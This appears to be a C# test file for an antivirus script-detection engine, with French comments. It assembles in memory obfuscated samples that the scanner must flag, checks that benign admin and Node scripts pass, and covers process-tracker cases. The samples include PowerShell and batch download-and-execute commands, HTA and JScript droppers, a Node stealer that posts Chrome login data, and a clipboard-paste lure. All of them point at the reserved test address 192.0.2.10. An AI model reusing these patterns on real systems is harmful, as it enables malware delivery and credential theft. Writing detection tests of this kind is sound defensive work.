using System.Diagnostics;
using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Scripts;
using Rempart.Core.Models;

namespace Rempart.Service.Cli;

/// <summary>
/// Cerveau « scripts » : imitations INOFFENSIVES de scripts camouflés (adresses réservées aux tests 192.0.2.x, jamais
/// exécutées, analysées en mémoire) et scripts sains ordinaires. Les mots sensibles sont découpés (S) pour que ce programme
/// ne contienne aucun motif d'attaque complet.
/// </summary>
internal static class ScriptBrainTests
{
    private static string S(params string[] parts) => string.Concat(parts);

    private static byte[] Text(string s) => Encoding.UTF8.GetBytes(s);

    public static void Run(ScanEngine engine, ScanOptions options, Action<string, bool, string> truth)
    {
        var o = new ScanOptions
        {
            MaliciousThreshold = options.MaliciousThreshold,
            SuspiciousThreshold = options.SuspiciousThreshold,
            UseCache = false
        };

        ScanResult Scan(string script, string name) => engine.ScanBuffer(Text(script), name, o);

        void Caught(string label, string script, string name)
        {
            var r = Scan(script, name);
            var brain = r.Findings.FirstOrDefault(f => f.RuleId == ScriptBrain.RuleId);
            truth($"Cerveau scripts : {label} ({r.Score})", r.Verdict == Verdict.Malicious && brain is not null,
                "neutralisé dès l'arrivée, avec explication");
        }

        void Calm(string label, string script, string name)
        {
            var r = Scan(script, name);
            truth($"Cerveau scripts : {label} ({r.Score})", r.Verdict != Verdict.Malicious && r.Findings.All(f => f.RuleId != ScriptBrain.RuleId),
                "aucun avis du cerveau (faux positif évité)");
        }

        string url = "http://192.0.2.10/";

        // 1. JScript : objet et méthode découpés, commande en codes de caractères.
        string js = "var a = \"WS\" + \"cr\" + \"ipt\" + \".\" + \"Sh\" + \"ell\";\n" +
                    "var o = new this[\"Acti\" + \"veX\" + \"Object\"](a);\n" +
                    "var c = String.fromCharCode(112,111,119,101,114,115,104,101,108,108) + \" -w hidden -c \\\"iwr " + url + "a.txt -OutFile $env:TEMP\\\\a.txt\\\"\";\n" +
                    "o[\"Ru\" + \"n\"](c, 0, false);\n";
        Caught("JScript qui cache son objet et sa commande", js, "facture.js");

        // 2. VBScript : code entier écrit en Chr() accumulés, puis Execute.
        string hiddenVbs = S("Create", "Object(\"WScr", "ipt.She", "ll\").R", "un \"cmd /c cu", "rl -o %TE", "MP%\\x.exe ", url, "x.exe\", 0");
        var vbs = new StringBuilder("Dim s\r\n");
        foreach (char ch in hiddenVbs)
        {
            vbs.Append("s = s & Chr(").Append((int)ch).Append(")\r\n");
        }

        vbs.Append("Exe").Append("cute s\r\n");
        Caught("VBScript écrit en codes de caractères", vbs.ToString(), "commande.vbs");

        // 3. PowerShell : commande encodée en Base64 (UTF-16).
        string inner = S("I", "EX (New-Obj", "ect Net.Web", "Client).Down", "loadString('", url, "p.ps1')");
        string ps = "$e = '" + Convert.ToBase64String(Encoding.Unicode.GetBytes(inner)) + "'\r\n" +
                    S("power", "shell") + " -NoProfile -WindowStyle Hidden -EncodedCommand $e\r\n";
        Caught("PowerShell à commande encodée", ps, "mise-a-jour.ps1");

        // 4. PowerShell : codes de caractères puis exécution dynamique.
        string payload = S("iwr ", url, "q.ps1 -UseBasicParsing | i", "ex");
        string codes = string.Join(",", payload.Select(ch => ((int)ch).ToString(System.Globalization.CultureInfo.InvariantCulture)));
        Caught("PowerShell en codes de caractères", "$c = -join ((" + codes + ") | % {[char]$_})\r\n& ([scriptblock]::Create($c))\r\n", "outil.ps1");

        // 5. Batch : commande reconstituée par fragments de variables et bruit.
        var bat = new StringBuilder("@echo off\r\nset a=po\r\nset b=wer\r\nset c=shell\r\n");
        bat.Append("%a%%b%%c% -w h").Append("idden -c \"iwr ").Append(url).Append("b.exe -OutFile %TEMP%\\b.exe; start %TEMP%\\b.exe\"\r\n");
        for (int i = 0; i < 8; i++)
        {
            bat.Append("c%qz").Append(i).Append("%u%xw").Append(i).Append("%rl -o %TEMP%\\f").Append(i).Append(".txt ").Append(url).Append("f.txt\r\n");
        }

        Caught("Batch à fragments de variables", bat.ToString(), "installer.cmd");

        // 6. JScript qui transporte un programme encodé (faux programme minimal, inerte).
        var program = new byte[512];
        program[0] = (byte)'M';
        program[1] = (byte)'Z';
        BitConverter.GetBytes(0x80).CopyTo(program, 0x3C);
        program[0x80] = (byte)'P';
        program[0x81] = (byte)'E';
        string dropper = "var d = \"" + Convert.ToBase64String(program) + "\";\n" +
                         S("var x = new Active", "XObject(\"MSXML2.DOM", "Document\").createElement(\"b\"); x.dataType = \"bin.", "base64\"; x.text = d;\n") +
                         S("var s = new Active", "XObject(\"ADODB.Str", "eam\"); s.Type = 1; s.Open(); s.Write(x.nodeTyped", "Value); s.Save", "ToFile(\"C:\\\\Users\\\\Public\\\\u.exe\", 2);\n");
        Caught("JScript qui transporte un programme", dropper, "document.js");

        // 7. Script gonflé (2 Mo de lignes inutiles) avec la commande cachée au milieu : dépliage borné dans le temps.
        var big = new StringBuilder();
        for (int i = 0; i < 26_000; i++)
        {
            big.Append("var q").Append(i).Append(" = \"").Append((i * 7919 % 100_000).ToString("D5", System.Globalization.CultureInfo.InvariantCulture))
                .Append("kxqzvbnmlpoiuytrewq\"; // ").Append(i % 13 == 0 ? "remplissage sans aucun sens\n" : "\n");
            if (i == 13_000)
            {
                big.Append(js);
            }
        }

        var sw = Stopwatch.StartNew();
        var padded = Scan(big.ToString(), "LPO-2026-0042.js");
        truth($"Cerveau scripts : script gonflé de 2 Mo ({padded.Score}, {sw.Elapsed.TotalSeconds:F1} s)",
            padded.Verdict == Verdict.Malicious && sw.Elapsed < TimeSpan.FromSeconds(20), "neutralisé, sans y passer des minutes");

        // Dépliage : chaque procédé reconnu.
        var reversed = ScriptBrain.Examine("Dim t\r\nt = StrReverse(\"" + new string(S("cmd /c ", "whoami").Reverse().ToArray()) + "\")\r\n", ".vbs");
        truth("Déplieur : texte inversé (VBScript)", reversed.Unfold.Techniques.Contains(ScriptUnfolder.TReverse) &&
                                                     reversed.Unfold.Commands.Any(c => c.Contains("whoami", StringComparison.Ordinal)), "commande retrouvée");
        var markers = ScriptBrain.Examine("var u = \"h#t#t#p#:#/#/#1#9#2#.#0#.#2#.#1#0#/#z#.#e#x#e#\".split(\"#\").join(\"\");\n", ".js");
        truth("Déplieur : caractères parasites retirés (JScript)", markers.Unfold.Techniques.Contains(ScriptUnfolder.TMarkers) &&
                                                                     markers.Unfold.Normalized.Contains(url + "z.exe", StringComparison.Ordinal), "adresse retrouvée");
        var format = ScriptBrain.Examine("$n = \"{2}{0}{1}\" -f 'ke-Exp','ression','Invo'\r\n", ".ps1");
        truth("Déplieur : texte réordonné (PowerShell -f)", format.Unfold.Normalized.Contains(S("Invoke-", "Expression"), StringComparison.Ordinal),
            "nom de commande retrouvé");
        var replaced = ScriptBrain.Examine("$a = 'NeXXXw-ObjXXXect' -replace 'XXX',''\r\n", ".ps1");
        truth("Déplieur : -replace (PowerShell)", replaced.Unfold.Normalized.Contains("New-Object", StringComparison.Ordinal), "texte rétabli");

        // 8. Fichier de commandes Batch nommé « .ps1 » (type annoncé faux) : télécharge une archive, la décompresse dans un dossier
        //    de l'utilisateur, puis lance le programme qu'elle contient. Lu dans son vrai langage.
        string kong = "@echo off\r\n" +
                      "for /f \"tokens=3\" %%a in ('reg query \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Shell Folders\" /v \"Local AppData\" ^| find \"REG_\"') do set d=%%a\r\n" +
                      "cd /d \"%d%\" || exit /b 1\r\n" + S("cu", "rl -s -L -o pkg.zip ", url, "pkg.zip\r\n") +
                      "if errorlevel 1 (echo dl fail>>r.log & exit /b 1)\r\n" + S("ta", "r -xf pkg.zip\r\n") + "if not exist vclreg.exe exit /b 1\r\n" +
                      S("sta", "rt \"\" vclreg.exe\r\n");
        truth("Déplieur : Batch déguisé en .ps1 lu comme du Batch", ScriptUnfolder.Detect(kong, ".ps1") == ScriptLanguage.Batch, "langage d'après le contenu");
        // Sans contexte, alerte (70) : un fichier de commandes peut installer un outil honnête. Arrivé d'Internet (marque du Web,
        // +10), il atteint le seuil d'arrêt (80) : c'est le cas réel.
        var kongScan = Scan(kong, "correctif.ps1");
        truth($"Cerveau scripts : Batch déguisé qui télécharge, décompresse et lance ({kongScan.Score})",
            kongScan.Score >= 70 && kongScan.Score + 10 >= o.MaliciousThreshold && kongScan.Findings.Any(f => f.RuleId == ScriptBrain.RuleId),
            "signalé dès l'arrivée, arrêté s'il vient d'Internet");

        // 9. Batch qui lance PowerShell sans fenêtre avec un script où chaque mot utile est noyé dans des lettres parasites
        //    (un caractère gardé sur cinq), comme les chargeurs GuLoader et Remcos.
        static string Stride(string clear)
        {
            var sb = new StringBuilder("qzkw");
            foreach (char ch in clear)
            {
                sb.Append(ch).Append("xqvz");
            }

            return sb.ToString();
        }

        string strided = "function Plsening ($Dossers) { $Stamtavle = 4; do { $Dagudflugts += $Dossers[$Stamtavle]; $Stamtavle += 5 } until (!$Dossers[$Stamtavle]); $Dagudflugts }; " +
                         "$Kommando = Plsening '" + Stride(S("i", "ex")) + "'; $arb = New-Object -ComObject (Plsening '" + Stride(S("Msxml2.XML", "HTTP")) + "'); " +
                         "$arb.open('GET', (Plsening '" + Stride(url + "Vesterbro.bin") + "'), $false); $arb.send(); .($Kommando) $arb.responseText";
        Caught("Batch qui lance un PowerShell aux mots noyés", "@echo off\r\n" + S("start /min power", "shell.exe -windowstyle hid", "den \"") + strided + "\"\r\nexit\r\n",
            "Remise.bat");
        var decoded = ScriptBrain.Examine(strided.Replace("; ", ";\r\n", StringComparison.Ordinal), ".ps1");
        truth("Déplieur : un caractère sur cinq (PowerShell)", decoded.Unfold.Techniques.Contains(ScriptUnfolder.TStride) &&
                                                               decoded.Unfold.Normalized.Contains(url + "Vesterbro.bin", StringComparison.Ordinal), "adresse retrouvée");
        string forLoop = "function Tyre ($Laks){ $Ord = ''; For ($Idx = 4; $Idx -lt $Laks.Length - 1; $Idx += 5) { $Ord = $Ord + $Laks.Substring($Idx, 1) }; $Ord }\r\n" +
                         "$Bevis = Tyre '" + Stride(S("i", "ex")) + "'\r\n$Kilde = New-Object -ComObject (Tyre '" + Stride(S("Msxml2.XML", "HTTP")) + "')\r\n" +
                         "$Kilde.open('GET', (Tyre '" + Stride(url + "k.bin") + "'), $false)\r\n$Kilde.send()\r\n& ($Bevis) $Kilde.responseText\r\n";
        Caught("PowerShell aux mots noyés (Substring)", forLoop, "Faktura.ps1");

        // 10. HTA qui transporte un gros contenu encodé (illisible, comme une charge chiffrée), le décode, l'enregistre puis le lance.
        var noise = new byte[13_000];
        new Random(7).NextBytes(noise);
        string carrier = "<html><head><HTA:APPLICATION WINDOWSTATE=\"minimize\"/></head><body>\r\n<script language=\"VBScript\">\r\n" +
                         "Dim d : d = \"" + Convert.ToBase64String(noise) + "\"\r\n" +
                         S("Set x = CreateObject(\"Msxml2.DOM", "Document\").createElement(\"b\") : x.DataType = \"bin.", "base64\" : x.Text = d\r\n") +
                         S("Set st = CreateObject(\"ADODB.Str", "eam\") : st.Type = 1 : st.Open : st.Write x.NodeTypedValue\r\n") +
                         S("st.Save", "ToFile \"C:\\Users\\Public\\upd.dat\", 2\r\n") +
                         S("CreateObject(\"WScr", "ipt.Shell\").Run \"rund", "ll32 C:\\Users\\Public\\upd.dat,Start\", 0\r\n") + "</script></body></html>\r\n";
        Caught("HTA qui transporte un gros contenu encodé", carrier, "Avis.hta");

        // 11. Le même Batch, avec le chemin complet de l'interpréteur (avec ou sans guillemets) : c'est le même code caché.
        string home = S("%SystemRoot%\\System32\\Windows", "PowerShell\\v1.0\\power", "shell.exe");
        Caught("Batch qui donne le chemin complet de l'interpréteur", "@echo off\r\nstart /min \"\" \"" + home + "\" -windowstyle hidden \"" + strided + "\"\r\nexit\r\n", "Bon.bat");
        Caught("Batch qui donne ce chemin sans guillemets", "@echo off\r\nstart /min " + home + " -windowstyle hidden \"" + strided + "\"\r\nexit\r\n", "Bon.cmd");

        // 12. Pages HTA de quelques lignes.
        string lure = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), "Downloads", "essai.hta");
        var small = Scan("<html><script language=\"JScript\">" + S("var x=new Active", "XObject(\"MSXML2.XML", "HTTP\");x.open(\"GET\",\"") + url + S("a\",false);x.send();") +
            S("var f=new Active", "XObject(\"Scripting.FileSystem", "Object\");var s=f.CreateText", "File(\"C:\\\\Users\\\\Public\\\\a.txt\",true);s.Write(x.responseText);s.Close();") + "</script></html>", lure);
        truth($"Cerveau scripts : page HTA qui télécharge puis enregistre ({small.Score})", small.Score >= o.SuspiciousThreshold && small.Findings.Any(f => f.RuleId == ScriptBrain.RuleId), "au moins une alerte");

        WebTests(truth, url);

        // Gestes ordinaires voisins : aucun avis.
        Calm("Batch qui télécharge et décompresse un outil dans son dossier",
            "@echo off\r\nsetlocal\r\ncd /d \"%~dp0\"\r\n" + S("cu", "rl -L -o tools.zip https://example.com/tools.zip\r\n") + "if errorlevel 1 exit /b 1\r\n" +
            S("ta", "r -xf tools.zip\r\n") + "tools\\gen.exe --all\r\n" + S("sta", "rt \"\" tools\\viewer.exe\r\n"), "prepare.cmd");
        Calm("installation PowerShell qui décompresse dans Temp",
            "$zip = Join-Path $env:TEMP 'outil.zip'\r\nInvoke-WebRequest -Uri 'https://example.com/outil.zip' -OutFile $zip\r\n" +
            "Expand-Archive -Path $zip -DestinationPath (Join-Path $env:TEMP 'outil') -Force\r\nStart-Process (Join-Path $env:TEMP 'outil\\setup.exe') -Wait\r\n",
            "installer-outil.ps1");
        Calm("PowerShell qui lit un texte hexadécimal par paires",
            "function ConvertFrom-Hex ($Text) { $bytes = @(); for ($i = 0; $i -lt $Text.Length; $i += 2) { $bytes += [Convert]::ToByte($Text.Substring($i, 2), 16) }; $bytes }\r\n" +
            "$b = ConvertFrom-Hex '48656c6c6f'\r\nWrite-Host ([Text.Encoding]::ASCII.GetString($b))\r\n", "hex.ps1");
        truth("Déplieur : vrai PowerShell reste PowerShell", ScriptUnfolder.Detect("param($Path)\r\nif (-not (Test-Path $Path)) { exit 1 }\r\nGet-ChildItem $Path | ForEach-Object { $_.Name }\r\nexit 0\r\n", ".ps1") == ScriptLanguage.PowerShell,
            "pas pris pour du Batch");

        // Service Windows Installer : jamais gelé (il sert toutes les installations) ; un msiexec client, ou lancé par un faux
        // services.exe, reste jugé comme les autres.
        string sys32 = Environment.GetFolderPath(Environment.SpecialFolder.System);
        var tracker = new Core.ProcessTracker(new TrustVerifier());
        tracker.OnStart(900_001, 4, Path.Combine(sys32, "services.exe"), DateTime.UtcNow);
        var msiService = tracker.OnStart(900_002, 900_001, Path.Combine(sys32, "msiexec.exe"), DateTime.UtcNow);
        msiService.CommandLine = Path.Combine(sys32, "msiexec.exe") + " /V";
        var msiClient = tracker.OnStart(900_003, 900_009, Path.Combine(sys32, "msiexec.exe"), DateTime.UtcNow);
        msiClient.CommandLine = "\"" + Path.Combine(sys32, "msiexec.exe") + "\" /i \"C:\\Users\\Public\\paquet.msi\" /V";
        tracker.OnStart(900_004, 900_009, Path.Combine(Path.GetTempPath(), "services.exe"), DateTime.UtcNow);
        var msiFake = tracker.OnStart(900_005, 900_004, Path.Combine(sys32, "msiexec.exe"), DateTime.UtcNow);
        msiFake.CommandLine = Path.Combine(sys32, "msiexec.exe") + " /qn";
        truth("Service Windows Installer : jamais mis en pause", tracker.IsInstallerService(msiService) && tracker.IsCritical(msiService), "protégé");
        truth("msiexec client (même avec /V à la fin) : jugé normalement", !tracker.IsInstallerService(msiClient) && !tracker.IsInstallerService(msiFake),
            "pas confondu avec le service");

        // Scripts sains ordinaires : aucun avis.
        Calm("VBScript d'administration ordinaire",
            "Option Explicit\r\nDim sh, fso, msg\r\nSet sh = CreateObject(\"WScript.Shell\")\r\nSet fso = CreateObject(\"Scripting.FileSystemObject\")\r\n" +
            "msg = \"Bonjour \" & sh.ExpandEnvironmentStrings(\"%USERNAME%\") & \", sauvegarde terminée.\"\r\n" +
            "Set re = New RegExp\r\nre.Pattern = \"\\d+\"\r\nSet m = re.Execute(msg)\r\nsh.Run \"notepad.exe C:\\rapport.txt\", 1, False\r\nWScript.Echo msg\r\n",
            "sauvegarde.vbs");
        Calm("bibliothèque JavaScript (Node)",
            "'use strict';\nconst path = require('path');\nmodule.exports = function (s) { return eval('(' + s + ')'); };\n" +
            "var b = \"" + Convert.ToBase64String(new byte[3000]) + "\";\n", "utils.js");
        var bundle = new StringBuilder("\"use strict\";\n");
        for (int i = 0; i < 60; i++)
        {
            bundle.Append("/***/ ").Append(i).Append(": ((module, exports, __webpack_require__) => { const m").Append(i)
                .Append(" = __webpack_require__(").Append(i + 100).Append("); module.exports = { run: (a) => \"wmic \" + \"process \" + a }; }),\n");
        }

        bundle.Append("const isPowerShell = shellPath.endsWith('pwsh.exe');\nconst vbs = 'Set sh = CreateObject(\"WScript.Shell\")';\n");
        Calm("extension d'éditeur (bundle Node qui cite WSH)", bundle.ToString(), "main.js");
        Calm("script Batch de compilation",
            "@echo off\r\nsetlocal\r\nset OUT=%~dp0build\r\nif not exist \"%OUT%\" mkdir \"%OUT%\"\r\necho Compilation ^& tests ^> %OUT%\\log.txt\r\n" +
            "\"%JAVA_HOME%\\bin\\javac\" -d \"%OUT%\" src\\*.java\r\nif errorlevel 1 goto :erreur\r\necho OK\r\ngoto :eof\r\n:erreur\r\necho Echec\r\n",
            "build.cmd");
        Calm("installation PowerShell ordinaire",
            "$ErrorActionPreference = 'Stop'\r\n$dest = Join-Path $env:TEMP 'setup.msi'\r\nWrite-Host (\"Téléchargement vers {0}\" -f $dest)\r\n" +
            "Invoke-WebRequest -Uri 'https://example.com/setup.msi' -OutFile $dest\r\nStart-Process msiexec.exe -ArgumentList '/i', $dest, '/qb' -Wait\r\n",
            "installer.ps1");
        Calm("script WSH qui écrit un rapport HTML",
            "var fso = new ActiveXObject(\"Scripting.FileSystemObject\");\nvar f = fso.CreateTextFile(\"rapport.html\", true);\n" +
            "for (var i = 0; i < 10; i++) { f.WriteLine(\"<tr><td>\" + i + \"</td><td>\" + (i * i) + \"</td></tr>\"); }\nf.Close();\n" +
            "new ActiveXObject(\"WScript.Shell\").Run(\"rapport.html\");\n", "rapport.js");
    }

    /// <summary>Scripts Node et pages web, exécutés dans le bac à sable (rien n'est réellement téléchargé, lu ni lancé).</summary>
    private static void WebTests(Action<string, bool, string> truth, string url)
    {
        ThreatFinding? Judge(string script, string name) =>
            ScriptBrain.Examine(script, Path.GetExtension(name), ScriptEmulator.Evidence(ScriptEmulator.Emulate(script, Path.GetExtension(name), name))).Finding;

        void Bad(string label, string script, string name, string threat, int atLeast)
        {
            var f = Judge(script, name);
            truth($"Bac à sable web : {label} ({f?.Score ?? 0})", f is not null && f.Score >= atLeast && f.Name == "Rempart:Script/" + threat, f?.Name ?? "aucun avis");
        }

        void Fine(string label, string script, string name)
        {
            var f = Judge(script, name);
            truth($"Bac à sable web : {label}", f is null, f?.Description ?? "aucun avis (faux positif évité)");
        }

        Bad("programme Node qui exécute le code reçu", S("const https = require('https');\nhttps.get('", url, "a', r => { let d = ''; r.on('data', c => d += c); r.on('end', () => { ev", "al(d); }); });\n"), "index.js", "RemoteCode", 85);
        Bad("module Node (import, await) qui exécute le code reçu", S("import axios from \"axios\";import{createRequire as c}from\"module\";const require=c(import.meta.url);const r=await axios.get(\"", url, "api\");new Func", "tion(\"require\",r.data.model)(require);\n"), "index.mjs", "RemoteCode", 85);
        Bad("programme Node qui lit les mots de passe du navigateur", "const fs = require('fs'), path = require('path'), axios = require('axios');\nconst base = path.join(process.env.LOCALAPPDATA, 'Google', 'Chrome', 'User Data');\n" +
            S("for (const p of fs.readdirSync(base)) { const f = path.join(base, p, 'Login", " Data'); if (fs.existsSync(f)) { const b = fs.readFileSync(f); axios.post('", url, "up', { n: p, d: b.toString('base64') }); } }\n"), "outil.js", "Stealer", 85);
        Bad("programme Node qui dépose et lance dans Temp", "import fs from 'node:fs'; import { spawn } from 'node:child_process'; import path from 'node:path'; import os from 'node:os';\n" +
            S("const p = path.join(os.tmpdir(), 'upd.exe'); const r = await fetch('", url, "u.bin'); fs.writeFileSync(p, Buffer.from(await r.arrayBuffer())); spa", "wn(p, [], { detached: true }).unref();\n"), "maj.mjs", "Downloader", 70);
        Bad("page web qui place une commande dans le presse-papiers", "document.addEventListener('DOMContentLoaded', function () { var b = document.getElementById('v'); b.addEventListener('click', function () {\n" +
            S(" var t = document.createElement('textarea'); t.value = 'power", "shell -w h -c \"iw", "r ", url, "x | ie", "x\"'; document.body.appendChild(t); t.select(); document.execCommand('copy'); }); });\n"), "verif.js", "PastedCommand", 85);

        Fine("serveur Node ordinaire", "const express = require('express'); const app = express(); const fs = require('fs'); app.get('/', (q, r) => r.send(fs.readFileSync('index.html', 'utf8'))); app.listen(3000);\n", "serveur.js");
        Fine("outil Node qui compile", "const { execSync } = require('child_process'); const fs = require('fs'); execSync('git rev-parse HEAD'); execSync('tsc -p .'); fs.writeFileSync('dist/version.json', '{}');\n", "build.js");
        Fine("outil Node qui télécharge des données", "const https = require('https'), fs = require('fs'); https.get('" + url + "data.json', r => { const f = fs.createWriteStream('data.json'); r.pipe(f); f.on('finish', () => console.log('ok')); });\n", "donnees.js");
        Fine("page web ordinaire", "(function () { window.addEventListener('load', function () { var n = document.querySelector('.menu'); n.addEventListener('click', function () { n.classList.toggle('open'); navigator.clipboard.writeText('" + url + "partage'); }); fetch('/api').then(function (r) { return r.json(); }).then(function (j) { n.textContent = j.name; }); }); })();\n", "menu.js");
        Fine("bibliothèque universelle", "(function (root, factory) { if (typeof define === 'function' && define.amd) { define([], factory); } else if (typeof module === 'object' && module.exports) { module.exports = factory(); } else { root.Lib = factory(); } }(this, function () { return { add: function (a, b) { return a + b; } }; }));\n", "lib.js");
    }
}
